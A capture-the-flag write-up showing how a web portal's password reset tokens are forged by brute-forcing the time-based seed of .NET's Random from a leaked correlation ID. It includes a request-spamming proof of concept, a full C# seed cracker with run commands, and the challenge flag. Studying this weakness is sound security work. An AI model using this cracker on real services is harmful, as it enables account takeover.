# Juleportal

Jeg tror det er det er noe spennende inne på denne serveren, men dessverre er det bare administratoren `admin@nordpolen.jul` som har tilgang.

Kan du hjelpe meg å komme rundt det?

[⬇️ handout.zip](./handout.zip)

# Writeup

Looking at the provided files I see a simple register, login, forgot and reset password functionality. What stands out is a file named `SlumptallsgeneratorTjeneste.cs`. Any service written with Norwegian names is suspicious in my book. So basically this whole project is suspicious.

Well looking at the code it uses `new Random()` to generate a token. This uses the system uptime in ms as a seed [according to this](https://learn.microsoft.com/en-us/dotnet/fundamentals/runtime-libraries/system-random), I quote: "In .NET Framework, the default seed value is time-dependent".

I tried a [POC](spam.py) of sending multiple login requests quickly to see if I was able to get the same correlation id twice and sure I got it after 6 tries.

```bash
╰─ $ python3 spam.py
7 200 {'suksess': False, 'melding': 'Ugyldig e-post eller passord', 'forespørselsId': 'fadc0abc-3bd6-7381-5e25-da8f08df1555'}
9 200 {'suksess': False, 'melding': 'Ugyldig e-post eller passord', 'forespørselsId': '679c052a-742e-c28c-6998-3d4f8c15a49c'}
3 200 {'suksess': False, 'melding': 'Ugyldig e-post eller passord', 'forespørselsId': '40237fd3-3067-2b8e-9ac5-0a6da30e74a3'}
4 200 {'suksess': False, 'melding': 'Ugyldig e-post eller passord', 'forespørselsId': 'bf4135d3-f58e-acc5-5200-fc5f72ae32f4'}
1 200 {'suksess': False, 'melding': 'Ugyldig e-post eller passord', 'forespørselsId': 'd281f8fe-1771-78c4-3968-96d0e631caf1'}
0 200 {'suksess': False, 'melding': 'Ugyldig e-post eller passord', 'forespørselsId': '1aa4f87c-eda0-948f-ccf4-d68cbc0745a9'}
5 200 {'suksess': False, 'melding': 'Ugyldig e-post eller passord', 'forespørselsId': '3e5fecd2-bab4-2efc-0a3b-ee51424ef046'} - DUPLICATE
2 200 {'suksess': False, 'melding': 'Ugyldig e-post eller passord', 'forespørselsId': '889a6680-ca90-6068-1553-3af8af9ccbdb'}
6 200 {'suksess': False, 'melding': 'Ugyldig e-post eller passord', 'forespørselsId': '3e5fecd2-bab4-2efc-0a3b-ee51424ef046'} - DUPLICATE
8 200 {'suksess': False, 'melding': 'Ugyldig e-post eller passord', 'forespørselsId': '96fe1c7b-3a14-1934-f3a6-ad6129e77f9e'}
```

Seeing in the same generator uses the same `new Random()` my first thought was to just spam generating reset tokens on both a known user and the admin user until I got a token collision. But that would require me to be able to retrieve the reset token, but this project has yet to implement sending emails. So I needed another way to leak the token.

Since Random is seeded with `Environment.TickCount` which is the system uptime in ms, I figured I could brute force the seed. When the server starts up the uptime is 0 and it counts up from there. Sending a request for forgotten password generates a token and a correlation id. I could then start from 0ms and working upwards and generate my own correlation ids until I found a match. Once I found a match I would know the seed used to generate the token and could generate the reset token for admin.

```csharp
using System;
using System.Threading.Tasks;

namespace RandomBruter {
    class bruteTheSeed{
        static void Main(string[] args) {
            string corrId = "";
            int startSeed = 1000 * 60 * 60 * 24 * 19; // Start 19 days out
            int stopSeed = int.MaxValue; // Go to max int around 24.8 days

            // Parse args: <corrId> [<startDay> <daysToTry>]
            if (args.Length >= 1)
                corrId = args[0];
            if (args.Length >= 2)
                startSeed = Int32.Parse(args[1]) * 60_000 * 60 * 24;
            if (args.Length >= 3)
                stopSeed = startSeed + (Int32.Parse(args[2]) * 60_000 * 60 * 24);

            bool found = false;
            object lockObj = new object();
            
            Console.WriteLine($"Starting brute force from {startSeed} to {stopSeed}");
            Console.WriteLine($"Looking for corrId: {corrId}");
            Console.WriteLine($"This may take a while... Ctrl+C to stop. (cpus: {Environment.ProcessorCount})");
            
            var options = new ParallelOptions { MaxDegreeOfParallelism = Environment.ProcessorCount };
            Parallel.For(startSeed, stopSeed, options, (i, state) => {
                var r = new Random(i);
                var bytes = new byte[16];
                r.NextBytes(bytes);
                var genCorrId = new Guid(bytes).ToString();

                // Print every day
                if (i % (60_000 * 60 * 24) == 0) {
                    Console.WriteLine($"Tried seed: {i} ({i / (60_000 * 60 * 24)} days)");
                }

                if (string.Equals(genCorrId, corrId, StringComparison.OrdinalIgnoreCase)) {
                    lock (lockObj) {
                        if (!found) {
                            found = true;
                            Console.WriteLine($"Matching corrid with {i}");
                            Console.WriteLine($"CorrId: {genCorrId}");
                            var codeBytes = new byte[10];
                            r = new Random(i);
                            r.NextBytes(codeBytes);
                            var resetCode = Convert.ToBase64String(codeBytes);
                            Console.WriteLine($"Reset Code: {resetCode}");
                            state.Stop();
                        }
                    }
                }
            });
        }
    }
}
```

To build and run the cracker:

```bash
docker build -t bruter .
docker run --rm bruter <correlation_id>
```

Now 6 minutes later I got it bruted and generated the reset code. Then I could just go to the website, select reset password for the admin and use the generated reset code to set a new password.

![reset](./assets/reset.png)

Now I just need to change the password and login!

![alt text](./assets/flag.png)

```bash

# Flag

```
JUL{s4mme_r4nd0m_hv4_3r_sj4n53n?!}
```